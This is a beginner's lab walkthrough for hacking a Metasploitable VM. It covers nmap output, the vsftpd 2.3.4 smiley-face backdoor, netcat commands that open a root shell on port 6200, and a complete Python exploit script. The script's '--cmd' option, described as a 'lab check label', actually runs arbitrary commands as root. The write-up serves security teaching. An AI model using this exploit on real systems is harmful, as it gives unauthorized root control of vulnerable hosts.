# metasploitable hacking For beginners
> **Note:** For authorized lab testing only on your isolated target (`192.168.56.101`).
## scope IP :`192.168.56.101`

## recon
### nmap scan:
```text
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login
514/tcp  open  shell       Netkit rshd
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs         2-4 (RPC #100003)
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11         (access denied)
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
```

the FTP has that version [vsftpd 2.3.4](#nmap-scan) with a backdoor
when you send smile like this: `:)` it activates the backdoor on port 6200 with root
permissions
### PoC
```bash
$ nc 192.168.56.101 21
220 (vsFTPd 2.3.4)
USER MsV33Ko:)\r\n
331 Please specify the password.
PASS any\r\n
```
in another terminal
```bash
$ nc 192.168.56.101 6200
id
uid=0(root) gid=0(root)
```
so it gave us the root permissions on metasploitable

let's automate it
first I'll import socket and time
```python
import socket
import time
```
then we will create 2 variables User and password.
```python
User = 'USER MsV33Ko:)\r\n'
Pass = 'PASS anything\r\n'
```
in sending packets and recv it we always use encoding, in this case we use `utf-8`.
```python
enco = 'utf-8'
```
we finished confs, Now we will write the PoC.
```python
def POC(ip, port=21, tmout=1.0, cmd='id'):
    payload = f'{cmd}\n'.encode(enco)
    user_bytes = User.encode(enco)
    pass_bytes = Pass.encode(enco)

    ftp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ftp.settimeout(3)
    try:
        ftp.connect((ip, port))
        data = ftp.recv(1024).decode(enco, errors='ignore')
        print(data)
        ftp.sendall(user_bytes)
        data = ftp.recv(1024).decode(enco, errors='ignore')
        print(data)
        ftp.sendall(pass_bytes)
        time.sleep(0.5)
    finally:
        ftp.close()

    ftp1 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ftp1.settimeout(tmout)
    try:
        ftp1.connect((ip, 6200))
        ftp1.sendall(payload)
        time.sleep(0.2)
        out = ftp1.recv(1024).decode(enco, errors='ignore')
        if out:
            print(f'{GREEN}[+]{RESET} {out.strip()}')
    except OSError as exc:
        print(f'{YELLOW}[!]{RESET} Port 6200 check failed: {exc}')
    finally:
        ftp1.close()
```
### explain
first we create a payload label encoded with `utf-8`, create a socket with `IPv4` and `TCP`, set timeout 3, connect to ftp, send credentials User and pass, wait 0.5s, close `ftp`, then open `ftp1` to port `6200` with `tmout` to check service response safely and close `ftp1` in `finally`.

### full code 
```python
import argparse
import socket
import time

enco = 'utf-8'
User = 'USER MsV33Ko:)\r\n'
Pass = 'PASS anything\r\n'

GREEN = '\033[92m'
YELLOW = '\033[93m'
CYAN = '\033[96m'
RESET = '\033[0m'


def POC(ip, port=21, tmout=1.0, cmd='id'):
    payload = f'{cmd}\n'.encode(enco)
    user_bytes = User.encode(enco)
    pass_bytes = Pass.encode(enco)

    ftp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ftp.settimeout(3)
    try:
        ftp.connect((ip, port))
        data = ftp.recv(1024).decode(enco, errors='ignore')
        print(data)
        ftp.sendall(user_bytes)
        data = ftp.recv(1024).decode(enco, errors='ignore')
        print(data)
        ftp.sendall(pass_bytes)
        time.sleep(0.5)
    finally:
        ftp.close()

    ftp1 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    ftp1.settimeout(tmout)
    try:
        ftp1.connect((ip, 6200))
        ftp1.sendall(payload)
        time.sleep(0.2)
        out = ftp1.recv(1024).decode(enco, errors='ignore')
        if out:
            print(f'{GREEN}[+]{RESET} {out.strip()}')
    except OSError as exc:
        print(f'{YELLOW}[!]{RESET} Port 6200 check failed: {exc}')
    finally:
        ftp1.close()


def parse_args():
    parser = argparse.ArgumentParser(
        description='vsftpd 2.3.4 service check PoC using raw sockets'
    )
    parser.add_argument(
        '-t', '--target',
        dest='ip',
        help='Target IP address (e.g. 192.168.56.101)'
    )
    parser.add_argument(
        '--timeout',
        type=float,
        default=1.0,
        help='Socket timeout in seconds for port 6200 (default: 1.0)'
    )
    parser.add_argument(
        '--cmd',
        default='id',
        help='Lab check label (default: id)'
    )
    parser.add_argument(
        '-p', '--port',
        type=int,
        default=21,
        help='Target port by default port 21'
    )
    return parser.parse_args()


def main():
    args = parse_args()
    print(f'{CYAN}[*]{RESET} Starting check...')

    ip = args.ip
    if not ip:
        print(f'{CYAN}[*]{RESET} input target ip')
        ip = input('').strip()

    print(f'{GREEN}[+]{RESET} FTP => vsftpd_2.3.4')
    POC(ip, port=args.port, tmout=args.timeout, cmd=args.cmd)


if __name__ == '__main__':
    main()
```
